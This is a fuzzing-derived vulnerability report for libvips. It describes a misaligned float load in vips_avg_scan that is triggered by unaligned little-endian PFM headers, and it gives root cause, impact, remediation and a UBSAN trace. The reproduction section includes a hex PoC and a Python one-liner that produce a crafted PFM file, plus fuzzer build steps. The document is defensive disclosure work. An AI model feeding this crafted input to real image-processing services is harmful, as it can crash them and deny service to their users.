# libvips

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-843
**Upstream report**: [#5187](https://github.com/libvips/libvips/issues/5187)
**Evidence type**: UBSAN

---


## Finding 1: libvips misaligned float load in vips_avg_scan triggered by unaligned PFM pixel buffer (UBSAN misaligned-load; DoS on strict-alignment architectures)

- **Severity**: medium
- **CWE**: CWE-843
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `libvips/arithmetic/avg.c:194:3 vips_avg_scan (root cause: libvips/foreign/ppmload.c vips_foreign_load_ppm_map uses the source buffer offset directly as the pixel buffer)`

**Root cause.** PFM (portable float map) images are handled by libvips' ppmload plugin. For little-endian PFM (negative scale in the header), vips_foreign_load_ppm_map() (libvips/foreign/ppmload.c) maps the source and passes the raw source buffer offset by header_offset ((char*)data + header_offset) directly to vips_image_new_from_memory() as the float pixel buffer -- no copy is made and no 4-byte alignment is guaranteed. When the PFM text header length is not a multiple of 4 (e.g. 'Pf\n100 2\n-1.0\n' is 14 bytes, 14 mod 4 = 2), the address is misaligned. The harness then calls vips_avg() to force pixel decoding, and the LOOP(float) macro in vips_avg_scan (avg.c:194) casts that pointer to float* and dereferences it to accumulate the mean -- a misaligned float load, i.e. undefined behaviour in C, reported by UBSAN as a runtime error.

**Impact.** A misaligned float load is undefined behaviour in C. On x86-64 it does not corrupt memory (ASAN reports nothing), but UBSAN logs a runtime error for every such input; builds using -fno-sanitize-recover=all (as this project's oss-fuzz-build.sh does) abort instead (AFL recorded SIGABRT/exit=134). On strict-alignment architectures (ARM32, SPARC, older MIPS) the hardware raises SIGBUS and the process crashes. Any server that accepts untrusted PFM images and processes pixels (thumbnails, statistics, format conversion -- vips_avg is only one of the pixel-walking entry points) can be reliably DoS'd by a crafted image. No out-of-bounds access, no information leak, and no RCE evidence.

**Remediation.** 1) In vips_foreign_load_ppm_map (and any loader path that hands buffers to vips_image_new_from_memory), guarantee the pixel start address is aligned to the element size: if header_offset is not element-aligned, memcpy the pixel data into an aligned vips_malloc() buffer instead of aliasing the source buffer; 2) more robustly, have vips_image_new_from_memory copy pixel rows into an aligned buffer, or require VIPS_IMAGE_SIZEOF_LINE buffers aligned to the largest scalar; 3) in the statistic/arithmetic LOOP macros (vips_avg_scan etc.) read scalars via memcpy (e.g. float v; memcpy(&v, p + i, sizeof(float))) to eliminate the misaligned-UB; 4) add regression tests: run vips_avg over little-endian PFM inputs whose header length mod 4 != 0 and assert no UBSAN runtime error in an UBSAN build.

**Reproduction.**

- PoC file: `afl_crashes/id:000000,sig:06,...`
- Exit code: `1`

```
Running LLVMFuzzerInitialize ...
continue...
../libvips/arithmetic/avg.c:194:3: runtime error: load of misaligned address 0x7bfff0fff81f for type 'float', which requires 4 byte alignment
0x7bfff0fff81f: note: pointer points here
 6a 50 36 0a 31  20 66 00 00 00 01 00 00  00 31 03 00 fe ff 00 0c  6a 50 36 0a 01 00 00 00  31 20 3c
             ^ 
    #0 0x55555587e01b in vips_avg_scan /src/libvips/build/../libvips/arithmetic/avg.c:194:3
    #1 0x55555588003b in vips_statistic_scan /src/libvips/build/../libvips/arithmetic/statistic.c:86:7
    #2 0x555555901043 in sink_work /src/libvips/build/../libvips/iofuncs/sink.c:417:12
    #3 0x55555611acc9 in vips_worker_work_unit /src/libvips/build/../libvips/iofuncs/threadpool.c:362:6
    #4 0x55555611acc9 in vips_thread_main_loop /src/libvips/build/../libvips/iofuncs/threadpool.c:388:12
    #5 0x555556282603 in vips_threadset_work /src/libvips/build/../libvips/iofuncs/threadset.c:187:3
    #6 0x5555558b2635 in vips_thread_run /src/libvips/build/../libvips/iofuncs/thread.c:112:11
    #7 0x7ffff6a99ae0  (/lib/x86_64-linux-gnu/libglib-2.0.so.0+0x7bae0) (BuildId: 233bd88e46d0de5b5b8bc651b488d0e96bd61348)
    #8 0x5555558353a6 in asan_thread_start(void*) /src/llvm-project/compiler-rt/lib/asan/asan_interceptors.cpp:239:28
    #9 0x7ffff6883608 in start_thread (/lib/x86_64-linux-gnu/libpthread.so.0+0x8608) (BuildId: 9753720502573b97dbac595b61fd72c2df18e078)
    #10 0x7ffff675f352 in __clone (/lib/x86_64-linux-gnu/libc.so.6+0x11f352) (BuildId: 5792732f783158c66fb4f3756458ca24e46e827d)

SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior ../libvips/arithmetic/avg.c:194:3
```

**Reproducer command.**

```bash
# ===== standalone reproduction (any machine, not depending on this server) =====
# prerequisite: a UBSAN-instrumented libvips fuzzer binary (see build steps below), or the docker environment used by the verifier.

# [1] restore the trigger input from the poc_hex embedded in this report (using crash_00 as example):
printf '%s' '50662350000c6a503650662350000c6a50360a312038214450000c6a50360a31206600000001000000310300feff000c6a50360a0100000031203c2144206e2b6e' | xxd -r -p > poc.pfm
#     or use a minimal hand-made POC (equivalent to the embedded pfm_100x2_h14.pfm):
#       python3 -c "import struct; h=b'Pf\n100 2\n-1.0\n'; open('poc.pfm','wb').write(h+struct.pack('<200f',*([1.0]*200)))"

# [2] build the fuzzer (libvips source + clang, ASAN+UBSAN) -- refer to the repository fuzz/oss_fuzz_build.sh:
#   git clone https://github.com/libvips/libvips && cd libvips
#   export CC=clang CXX=clang++
#   export CFLAGS="-fsanitize=address,undefined -fno-sanitize-recover=all -g -O1 -fno-omit-frame-pointer"
#   export CXXFLAGS="$CFLAGS"
#   meson setup build --prefix=$PWD/out --libdir=lib -Ddefault-library=static \
#     -Dexamples=false -Dman=false -Dpo=false -Dtests=false -Dtools=false \
#     -Dcplusplus=false -Dmodules=disabled -Dintrospection=disabled -Ddocs=false -Dcpp-docs=false
#   meson compile -C build && meson install -C build
#   save harness.cc (this task artifact, entry LLVMFuzzerTestOneInput, see the root-cause description in this report) together with a
#   a standalone driver providing main() (e.g. AFL++ libAFLDriver.a or libFuzzer -fsanitize=fuzzer) link:
#   clang++ $CXXFLAGS harness.cc out/lib/libvips.a $(pkg-config --libs vips) -pthread -fsanitize=fuzzer \
#     -o vips_image_new_from_buffer_fuzzer

# [3] run (the AFL standalone driver reads argv[1] as the fuzz input):
./vips_image_new_from_buffer_fuzzer poc.pfm
# expected output (UBSAN misaligned load report):
#   ../libvips/arithmetic/avg.c:194:3: runtime error: load of misaligned address 0x... for type 'float', which requires 4 byte alignment
#   SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior ../libvips/arithmetic/avg.c:194:3

# [optional] the docker reproduction actually used by the verifier (the image is an internal build environment):
#   docker run --rm -e UBSAN_OPTIONS=print_stacktrace=1:halt_on_error=0 \
#     -v $PWD/vips_image_new_from_buffer_fuzzer:/out/fuzzer -v $PWD:/replay:ro \
#     AEGIS/libvips-afl-env:latest /out/fuzzer /replay/poc.pfm
```

---
